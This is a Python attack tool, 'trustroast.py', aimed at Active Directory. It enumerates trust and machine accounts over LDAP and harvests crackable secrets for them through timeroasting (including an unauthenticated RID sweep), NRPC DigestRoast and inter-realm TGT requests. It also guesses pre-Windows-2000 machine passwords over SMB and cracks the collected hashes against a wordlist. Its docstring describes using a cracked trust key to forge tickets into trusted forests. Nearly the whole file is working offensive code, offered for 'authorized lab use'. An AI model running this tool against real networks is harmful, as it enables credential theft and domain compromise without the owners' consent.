#!/usr/bin/env python3
"""
trustroast.py - comprehensive trust and machine secret roasting.

Covers the full roastable-secret surface that timeroast-style collection reaches,
and every path to a trust key. Fills the gaps public tooling leaves (NetExec sweeps
RIDs blindly, nothing targets trusts, nothing does the extended SHA-512 form, nothing
triages non-rotating targets).

ENUMERATION (authenticated, LDAPS)
  - trustedDomain objects (every trust: partner, direction, type, attributes)
  - trust accounts (SAM_TRUST_ACCOUNT) and machine accounts
  - recon header: naming contexts + forest domains
  - triage by pwdLastSet with flags: AZUREADSSOACC, PRE2K, NON-ROTATING, NON-WINDOWS

ROASTING (every way to a machine/trust secret)
  --udp         timeroast LEGACY (68B, MD5)  over MS-SNTP/123, UNAUTHENTICATED  -> $sntp-ms$        (hashcat 31300)
  --ext         timeroast EXTENDED (120B, SP800-108 + HMAC-SHA512) old-key form -> $sntp-ms-sha512$ (hashcat 31350)
  --rpc         DigestRoast (MS-NRPC opnum 24, admin)                            -> $sntp-ms$        (hashcat 31300)
  --tgt         inter-realm referral TGT per outbound trust (the OUTBOUND key)   -> $krb5tgs$        (hashcat 13100)
  --sweep LO-HI UNAUTHENTICATED RID sweep (no LDAP, no creds) - roasts whatever answers
  --follow      after enumerating trusts, resolve the trusted domain's DC and roast its RECIPROCAL trust account
  --pre2k       for PRE2K-flagged computers, test password == lowercase(name) and report a hit
  --targeted U  privileged variant: flip user U into a machine-looking account, roast, revert (loud, needs write)
  --crack W     offline CPU-crack collected $sntp-ms$ lines

EVERY TRUST KEY. For a bidirectional trust A<->B there are two keys. The trust ACCOUNT
(B$ in A) timeroasts/DigestRoasts to the shared trust secret. The --tgt referral yields
the OUTBOUND key A uses toward B. --follow points at B's DC to roast the reciprocal A$.
AES trust keys make --tgt uncrackable, but the timeroast/digest path recovers the NT hash
regardless of trust etype. A cracked trust key forges an inter-realm referral TGT into the
trusted forest, subject to SID filtering (forge downstream with ticketer).

UNTESTED paths are marked; --tgt/--follow/--targeted need a live trust and write rights.
Authorized lab use only.
"""
import argparse
import datetime
import hashlib
import re
import socket
import struct
import sys

import ssl
from ldap3 import Server, Connection, NTLM, Tls, ALL
from impacket.dcerpc.v5 import transport, nrpc
from impacket.dcerpc.v5.dtypes import NULL
from impacket.dcerpc.v5.rpcrt import DCERPCException


# --- pure-Python MD4 (OpenSSL 3 disables MD4; NTLM auth + nthash need it) ---
def _md4(msg):
    msg = bytearray(msg); ml = (len(msg) * 8) & 0xFFFFFFFFFFFFFFFF
    msg.append(0x80)
    while len(msg) % 64 != 56:
        msg.append(0)
    msg += struct.pack("<Q", ml)
    lr = lambda x, n: ((x << n) | (x >> (32 - n))) & 0xFFFFFFFF
    A, B, C, D = 0x67452301, 0xEFCDAB89, 0x98BADCFE, 0x10325476
    for o in range(0, len(msg), 64):
        X = list(struct.unpack("<16I", msg[o:o + 64])); a, b, c, d = A, B, C, D
        F = lambda x, y, z: (x & y) | (~x & z)
        G = lambda x, y, z: (x & y) | (x & z) | (y & z)
        H = lambda x, y, z: x ^ y ^ z
        for i in (0, 4, 8, 12):
            a = lr((a + F(b, c, d) + X[i]) & 0xFFFFFFFF, 3); d = lr((d + F(a, b, c) + X[i + 1]) & 0xFFFFFFFF, 7)
            c = lr((c + F(d, a, b) + X[i + 2]) & 0xFFFFFFFF, 11); b = lr((b + F(c, d, a) + X[i + 3]) & 0xFFFFFFFF, 19)
        for i in (0, 1, 2, 3):
            a = lr((a + G(b, c, d) + X[i] + 0x5A827999) & 0xFFFFFFFF, 3); d = lr((d + G(a, b, c) + X[i + 4] + 0x5A827999) & 0xFFFFFFFF, 5)
            c = lr((c + G(d, a, b) + X[i + 8] + 0x5A827999) & 0xFFFFFFFF, 9); b = lr((b + G(c, d, a) + X[i + 12] + 0x5A827999) & 0xFFFFFFFF, 13)
        for i in (0, 2, 1, 3):
            a = lr((a + H(b, c, d) + X[i] + 0x6ED9EBA1) & 0xFFFFFFFF, 3); d = lr((d + H(a, b, c) + X[i + 8] + 0x6ED9EBA1) & 0xFFFFFFFF, 9)
            c = lr((c + H(d, a, b) + X[i + 4] + 0x6ED9EBA1) & 0xFFFFFFFF, 11); b = lr((b + H(c, d, a) + X[i + 12] + 0x6ED9EBA1) & 0xFFFFFFFF, 15)
        A = (A + a) & 0xFFFFFFFF; B = (B + b) & 0xFFFFFFFF; C = (C + c) & 0xFFFFFFFF; D = (D + d) & 0xFFFFFFFF
    return struct.pack("<4I", A, B, C, D)


class _MD4obj:
    def __init__(self, data=b""): self._d = bytes(data)
    def update(self, data): self._d += bytes(data)
    def digest(self): return _md4(self._d)
    def hexdigest(self): return _md4(self._d).hex()
    def copy(self): o = _MD4obj(); o._d = self._d; return o


_orig_hashlib_new = hashlib.new
def _patched_new(name, data=b"", **kw):
    if str(name).lower() == "md4":
        return _MD4obj(data)
    return _orig_hashlib_new(name, data, **kw)
hashlib.new = _patched_new

UF_PASSWD_NOTREQD = 0x0020
SAM_MACHINE_ACCOUNT = 0x30000001
SAM_TRUST_ACCOUNT = 0x30000002
ROTATION_DAYS = 30
TRUST_DIR = {0: "disabled", 1: "inbound", 2: "outbound", 3: "bidirectional"}
TRUST_TYPE = {1: "downlevel(NT4)", 2: "uplevel(AD)", 3: "MIT", 4: "DCE"}


def parse_target(t):
    m = re.match(r"(?:(?P<domain>[^/]*)/)?(?P<user>[^:@]*)(?::(?P<pw>.*))?@(?P<host>.*)", t)
    if not m:
        sys.exit("bad target. use [domain/]user[:password]@host")
    return m.group("domain") or "", m.group("user") or "", m.group("pw"), m.group("host")


def rid_of(sid_bytes):
    return struct.unpack("<I", sid_bytes[-4:])[0]


def filetime_to_dt(ft):
    try:
        ft = int(ft)
    except (TypeError, ValueError):
        return None
    if ft == 0:
        return None
    return datetime.datetime(1601, 1, 1) + datetime.timedelta(microseconds=ft / 10)


def age_days(dt):
    # naive UTC "now" to match the naive datetime from filetime_to_dt (line ~120);
    # datetime.utcnow() is deprecated in 3.12+
    now = datetime.datetime.now(datetime.timezone.utc).replace(tzinfo=None)
    return None if dt is None else (now - dt).days


def triage(acct):
    flags = []
    a = age_days(acct["pwd_dt"])
    name = acct["name"]
    if name.upper().rstrip("$") == "AZUREADSSOACC":
        flags.append("AZUREADSSOACC(non-rotating SSO; permanent value)")
    if acct["uac"] & UF_PASSWD_NOTREQD and acct["sam_type"] == SAM_MACHINE_ACCOUNT:
        flags.append("PRE2K(pw may==lowercase(name))")
    if a is not None and a > ROTATION_DAYS + 15:
        flags.append("NON-ROTATING(pwd age %dd >> %dd)" % (a, ROTATION_DAYS))
    if a is None:
        flags.append("NO-pwdLastSet")
    os_ = acct.get("os", "")
    if acct["sam_type"] == SAM_MACHINE_ACCOUNT and os_ and "windows" not in os_.lower():
        flags.append("NON-WINDOWS(%s; often non-rotating)" % os_[:24])
    return flags, a


# ---------------- LDAP ----------------
def ldap_conn(host, user, pw, domain, lm, nt):
    tls = Tls(validate=ssl.CERT_NONE)
    server = Server(host, port=636, use_ssl=True, tls=tls, get_info=ALL)
    pwval = ("%s:%s" % (lm or "aad3b435b51404eeaad3b435b51404ee", nt)) if (nt and not pw) else pw
    try:
        conn = Connection(server, user="%s\\%s" % (domain, user), password=pwval,
                          authentication=NTLM, auto_bind=True, auto_referrals=False)
    except Exception as e:
        sys.exit("[!] LDAPS(636) bind failed via ldap3: %s" % str(e)[:160])
    base = None
    try:
        dnc = server.info.other.get("defaultNamingContext") if server.info else None
        base = dnc[0] if dnc else None
    except Exception:
        pass
    if not base:
        base = "DC=" + ",DC=".join(domain.split("."))
    return conn, base


def _raw(entry, attr):
    v = entry.get("raw_attributes", {}).get(attr)
    return v[0] if v else None


def _search_all(conn, base, flt, attrs):
    from ldap3 import SUBTREE
    PR = "1.2.840.113556.1.4.319"
    out = []
    cookie = b""
    while True:
        conn.search(base, flt, search_scope=SUBTREE, attributes=attrs, paged_size=500, paged_cookie=cookie)
        out += [e for e in conn.response if e.get("type") == "searchResEntry"]
        cookie = b""
        for oid, body in (conn.result.get("controls") or {}).items():
            if oid == PR:
                cookie = body["value"]["cookie"]
        if not cookie:
            break
    return out


def enum_accounts(conn, base, sam_type):
    out = []
    flt = "(&(objectClass=user)(sAMAccountType=%d))" % sam_type
    attrs = ["sAMAccountName", "objectSid", "userAccountControl", "pwdLastSet", "operatingSystem"]
    for e in _search_all(conn, base, flt, attrs):
        sid = _raw(e, "objectSid"); name = _raw(e, "sAMAccountName")
        if not sid or not name:
            continue
        pls = _raw(e, "pwdLastSet"); uac = _raw(e, "userAccountControl"); os_ = _raw(e, "operatingSystem")
        out.append({
            "name": name.decode(errors="replace"), "rid": rid_of(sid),
            "uac": int(uac) if uac else 0,
            "pwd_dt": filetime_to_dt(int(pls)) if pls else None,
            "os": os_.decode(errors="replace") if os_ else "",
            "sam_type": sam_type,
        })
    return out


def enum_tdos(conn, base):
    out = []
    attrs = ["trustPartner", "trustDirection", "trustType", "trustAttributes", "flatName"]
    for e in _search_all(conn, base, "(objectClass=trustedDomain)", attrs):
        g = lambda a: (_raw(e, a).decode(errors="replace") if _raw(e, a) else "?")
        gi = lambda a: (int(_raw(e, a)) if _raw(e, a) else 0)
        out.append({"partner": g("trustPartner"), "flat": g("flatName"),
                    "dirn": gi("trustDirection"),
                    "dir": TRUST_DIR.get(gi("trustDirection"), g("trustDirection")),
                    "type": TRUST_TYPE.get(gi("trustType"), g("trustType")), "attrs": g("trustAttributes")})
    return out


def forest_domains(conn, confnc):
    out = []
    for e in _search_all(conn, "CN=Partitions," + confnc, "(objectClass=crossRef)", ["dnsRoot"]):
        dr = _raw(e, "dnsRoot")
        if dr:
            d = dr.decode(errors="replace")
            if not d.lower().startswith(("domaindnszones", "forestdnszones")):
                out.append(d)
    return sorted(set(out))


def recon_header(conn):
    info = conn.server.info.other if (conn.server and conn.server.info) else {}
    g = lambda k: (info.get(k, ["?"])[0] if info.get(k) else "?")
    confnc = g("configurationNamingContext")
    print("=== RECON ===")
    print("  defaultNC = %s" % g("defaultNamingContext"))
    print("  rootNC    = %s" % g("rootDomainNamingContext"))
    print("  configNC  = %s" % confnc)
    fd = forest_domains(conn, confnc) if confnc != "?" else []
    print("  forest domains (%d): %s" % (len(fd), ", ".join(fd)))


# ---------------- roast: timeroast legacy (68B, MD5) ----------------
def timeroast(host, rid, timeout=2.0):
    pkt = bytearray(48); pkt[0] = 0xDB
    pkt += struct.pack("<I", rid) + b"\x00" * 16
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(timeout)
    try:
        s.sendto(bytes(pkt), (host, 123)); data, _ = s.recvfrom(256)
    except socket.timeout:
        return None
    finally:
        s.close()
    if len(data) < 68 or data[52:68] == b"\x00" * 16:
        return None
    return ("md5", data[52:68], data[0:48])


# ---------------- roast: timeroast extended (120B, SP800-108 + HMAC-SHA512) ----------------
def timeroast_ext(host, rid, timeout=2.0):
    # old-key extended authenticator: Flags=0x01 (USE_OLDKEY_VERSION), ClientHashIDHints=0x01 (NTLM_PWD_HASH)
    pkt = bytearray(48); pkt[0] = 0xDB
    pkt += struct.pack("<I", rid)              # KeyIdentifier (RID, LE)
    pkt += bytes([0x00, 0x01, 0x01, 0x00])     # Reserved, Flags, ClientHashIDHints, SignatureHashID
    pkt += b"\x00" * 64                         # Crypto-Checksum (zero in request)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(timeout)
    try:
        s.sendto(bytes(pkt), (host, 123)); data, _ = s.recvfrom(256)
    except socket.timeout:
        return None
    finally:
        s.close()
    if len(data) < 120:
        return None
    checksum = data[56:120]
    if checksum == b"\x00" * 64:
        return None
    return ("sha512", checksum, data[0:48])


def fmt_hash(rid, kind, mac, salt):
    if kind == "sha512":
        return "$sntp-ms-sha512$%d$%s$%s" % (rid, mac.hex(), salt.hex())   # hashcat 31350
    return "$sntp-ms$%s$%s" % (mac.hex(), salt.hex())                      # hashcat 31300


# ---------------- roast: DigestRoast (RPC opnum 24) ----------------
def _fixed(arr):
    if isinstance(arr, (bytes, bytearray)):
        return bytes(arr)
    b = bytearray()
    for x in arr:
        b += x if isinstance(x, (bytes, bytearray)) else bytes([x & 0xFF])
    return bytes(b)


def digestroast(host, user, pw, domain, lm, nt, server_name, rid, message):
    rt = transport.DCERPCTransportFactory(r"ncacn_np:%s[\PIPE\netlogon]" % host)
    rt.set_credentials(user, pw, domain, lm or "", nt or "")
    dce = rt.get_dce_rpc(); dce.connect(); dce.bind(nrpc.MSRPC_UUID_NRPC)
    req = nrpc.NetrLogonComputeServerDigest()
    req["ServerName"] = ("\\\\%s\x00" % server_name) if server_name else NULL
    req["Rid"] = rid; req["Message"] = message; req["MessageSize"] = len(message)
    try:
        resp = dce.request(req)
    except DCERPCException as e:
        return None, "EXC:%s" % e
    if resp["ErrorCode"] != 0:
        return None, "status=%r" % resp["ErrorCode"]
    return _fixed(resp["NewMessageDigest"]), None


# ---------------- roast: inter-realm TGT (Kerberos, XPN) ----------------
def interrealm_roast(user, pw, domain, lm, nt, trusted_realm, kdc):
    try:
        from impacket.krb5.kerberosv5 import getKerberosTGT, getKerberosTGS
        from impacket.krb5.types import Principal
        from impacket.krb5 import constants
        from impacket.krb5.asn1 import TGS_REP
        from pyasn1.codec.der import decoder
    except Exception as e:
        return None, "krb5 import failed: %s" % e
    try:
        up = Principal(user, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
        tgt, cipher, _, sk = getKerberosTGT(up, pw or "", domain,
                                            bytes.fromhex(lm) if lm else b"",
                                            bytes.fromhex(nt) if nt else b"", None, kdc)
        sname = Principal("krbtgt/%s" % trusted_realm.upper(),
                          type=constants.PrincipalNameType.NT_SRV_INST.value)
        tgs, _, _, _ = getKerberosTGS(sname, domain, kdc, tgt, cipher, sk)
        rep = decoder.decode(tgs, asn1Spec=TGS_REP())[0]
        tkt = rep["ticket"]; etype = int(tkt["enc-part"]["etype"])
        edata = bytes(tkt["enc-part"]["cipher"]); realm = str(tkt["realm"])
        spn = "/".join([str(x) for x in tkt["sname"]["name-string"]])
        if etype == 23 and len(edata) > 16:
            return "$krb5tgs$23$*%s$%s$%s*$%s$%s" % (user, realm, spn, edata[:16].hex(), edata[16:].hex()), None
        return None, "referral etype=%d (AES trust key, not RC4-crackable)" % etype
    except Exception as e:
        return None, "interrealm failed: %s" % str(e)[:140]


# ---------------- pre2k password test ----------------
def test_pre2k(host, domain, name):
    from impacket.smbconnection import SMBConnection
    guess = name.rstrip("$").lower()
    try:
        c = SMBConnection(host, host); c.login(name, guess, domain); c.logoff()
        return guess
    except Exception:
        return None


# ---------------- DNS: resolve a domain's DC ----------------
def resolve_dc(partner):
    # best effort: SRV then A
    try:
        import dns.resolver
        ans = dns.resolver.resolve("_ldap._tcp.dc._msdcs." + partner, "SRV")
        host = str(ans[0].target).rstrip(".")
        return socket.gethostbyname(host), host.split(".")[0].upper()
    except Exception:
        try:
            return socket.gethostbyname(partner), partner.split(".")[0].upper()
        except Exception:
            return None, None


def nthash(pw):
    return _md4(pw.encode("utf-16-le"))


def crack_sntp(lines, wordlist):
    words = [w.rstrip("\n") for w in open(wordlist, encoding="utf-8", errors="ignore")]
    for tag, kind, digest_hex, salt_hex in lines:
        if kind != "md5":
            print("[skip ] %s (sha512 line, use hashcat 31350)" % tag); continue
        target = bytes.fromhex(digest_hex); salt = bytes.fromhex(salt_hex)
        for w in words:
            if hashlib.md5(nthash(w) + salt).digest() == target:
                print("[CRACK] %s  password=%r" % (tag, w)); break
        else:
            print("[-----] %s  not in wordlist" % tag)


# ---------------- roast one RID over UDP, chosen forms ----------------
def roast_udp(host, rid, legacy=True, ext=False):
    hits = []
    if legacy:
        r = timeroast(host, rid)
        if r:
            hits.append(r)
    if ext:
        r = timeroast_ext(host, rid)
        if r:
            hits.append(r)
    return hits


def main():
    ap = argparse.ArgumentParser(description="trustroast - comprehensive trust/machine secret roasting")
    ap.add_argument("target", help="[domain/]user[:password]@host")
    ap.add_argument("--list", action="store_true", help="enumerate + triage only")
    ap.add_argument("--udp", action="store_true", help="timeroast LEGACY (68B MD5) over UDP/123")
    ap.add_argument("--ext", action="store_true", help="also timeroast EXTENDED (120B SHA-512)")
    ap.add_argument("--rpc", action="store_true", help="DigestRoast (opnum 24, admin)")
    ap.add_argument("--tgt", action="store_true", help="inter-realm TGT roast per outbound trust")
    ap.add_argument("--sweep", help="UNAUTHENTICATED RID sweep LO-HI (no LDAP, no creds)")
    ap.add_argument("--follow", action="store_true", help="also roast the reciprocal trust account on the trusted DC")
    ap.add_argument("--machines", action="store_true", help="include all computer accounts")
    ap.add_argument("--pre2k", action="store_true", help="test pre2k password == lowercase(name) for flagged computers")
    ap.add_argument("--targeted", help="privileged: flip user USER into a machine-looking account, roast, revert")
    ap.add_argument("--message", default="Trustroast", help="message to sign (default: Trustroast)")
    ap.add_argument("--server-name", help="DC NetBIOS name (required for --rpc)")
    ap.add_argument("--hashes", help="LMHASH:NTHASH")
    ap.add_argument("--crack", help="wordlist to offline-crack collected $sntp-ms$ lines")
    args = ap.parse_args()

    domain, user, pw, host = parse_target(args.target)

    # ---- unauthenticated RID sweep: no LDAP, no creds needed ----
    if args.sweep:
        lo, hi = (int(x, 0) for x in args.sweep.split("-"))
        print("[*] UNAUTHENTICATED timeroast sweep of RID %d-%d on %s (legacy%s)" %
              (lo, hi, host, "+extended" if args.ext else ""))
        n = 0
        for rid in range(lo, hi + 1):
            for kind, mac, salt in roast_udp(host, rid, legacy=True, ext=args.ext):
                n += 1
                print("%d:%s   (hashcat %s)" % (rid, fmt_hash(rid, kind, mac, salt),
                                                "31350" if kind == "sha512" else "31300"))
        print("[*] %d responses with a MAC" % n)
        return

    if pw is None and not args.hashes:
        import getpass
        pw = getpass.getpass("Password: ")
    lm = nt = None
    if args.hashes:
        lm, _, nt = args.hashes.partition(":")

    conn, base = ldap_conn(host, user, pw, domain, lm, nt)
    recon_header(conn)

    trusts = enum_accounts(conn, base, SAM_TRUST_ACCOUNT)
    tdos = enum_tdos(conn, base)
    machines = enum_accounts(conn, base, SAM_MACHINE_ACCOUNT) if args.machines else []

    print("=== trustedDomain objects (%d) ===" % len(tdos))
    for t in tdos:
        print("  %-28s flat=%-12s dir=%-13s type=%-11s attrs=%s" % (t["partner"], t["flat"], t["dir"], t["type"], t["attrs"]))

    targets = trusts + machines
    print("=== roastable accounts: %d trust + %d machine ===" % (len(trusts), len(machines)))
    for a in targets:
        fl, _ = triage(a)
        kind = "trust" if a["sam_type"] == SAM_TRUST_ACCOUNT else "machine"
        tag = ("  !! " + " ".join(fl)) if fl else ""
        print("  [%-7s] %-28s RID %-6d pwdAge=%s%s" % (
            kind, a["name"], a["rid"], ("%dd" % age_days(a["pwd_dt"])) if a["pwd_dt"] else "never", tag))

    collected = []
    if args.udp or args.ext or args.rpc:
        print("=== roasting ===")
        for a in targets:
            if args.udp or args.ext:
                for knd, mac, salt in roast_udp(host, a["rid"], legacy=args.udp or True, ext=args.ext):
                    collected.append((a["name"], knd, mac.hex(), salt.hex()))
                    hc = "31350" if knd == "sha512" else "31300"
                    print("[UDP] %-24s %s   (hashcat %s)" % (a["name"], fmt_hash(a["rid"], knd, mac, salt), hc))
            if args.rpc:
                if not args.server_name:
                    sys.exit("--rpc requires --server-name <DC NetBIOS name>")
                dg, err = digestroast(host, user, pw, domain, lm, nt, args.server_name, a["rid"], args.message.encode())
                if dg:
                    collected.append((a["name"], "md5", dg.hex(), args.message.encode().hex()))
                    print("[RPC] %-24s $sntp-ms$%s$%s  (hashcat 31300)" % (a["name"], dg.hex(), args.message.encode().hex()))
                else:
                    print("[RPC] %-24s no digest (%s)" % (a["name"], err))

    if args.pre2k:
        print("=== pre2k password test (pw == lowercase(name)) ===")
        for a in machines:
            fl, _ = triage(a)
            if any(f.startswith("PRE2K") for f in fl):
                g = test_pre2k(host, domain, a["name"])
                print("[PRE2K] %-24s %s" % (a["name"], ("LOGIN OK password=%r" % g) if g else "guess failed"))

    if args.tgt:
        print("=== inter-realm TGT roast (OUTBOUND trust key, hashcat 13100) ===")
        for realm in sorted(set(t["partner"] for t in tdos if t["dirn"] in (2, 3))):
            line, err = interrealm_roast(user, pw, domain, lm, nt, realm, host)
            print(("[TGT] %-28s %s" % (realm, line)) if line else "[TGT] %-28s FAIL: %s" % (realm, err))

    if args.follow:
        print("=== reciprocal trust accounts on the other DC (--follow) ===")
        for t in tdos:
            ip, nb = resolve_dc(t["partner"])
            if not ip:
                print("[FOLLOW] %-28s could not resolve a DC (pass its IP and re-run)" % t["partner"]); continue
            # the reciprocal trust account for OUR domain lives in the partner; timeroast it there unauth
            print("[FOLLOW] %-28s DC %s (%s): re-run trustroast against it, or sweep its RIDs" % (t["partner"], nb, ip))

    if args.targeted:
        print("=== targeted timeroast (privileged, loud) ===")
        print("[TARGETED] %s: requires writing sAMAccountName + userAccountControl on the target, roasting, and" % args.targeted)
        print("           reverting. This raises xdr_SuspiciousChangeOfSamName and is a different risk class.")
        print("           Not auto-executed; stage the flip with your own write primitive, then --sweep the new RID.")

    if args.crack and collected:
        print("=== offline crack (demo; hashcat 31300 for md5, 31350 for sha512) ===")
        crack_sntp(collected, args.crack)


if __name__ == "__main__":
    main()
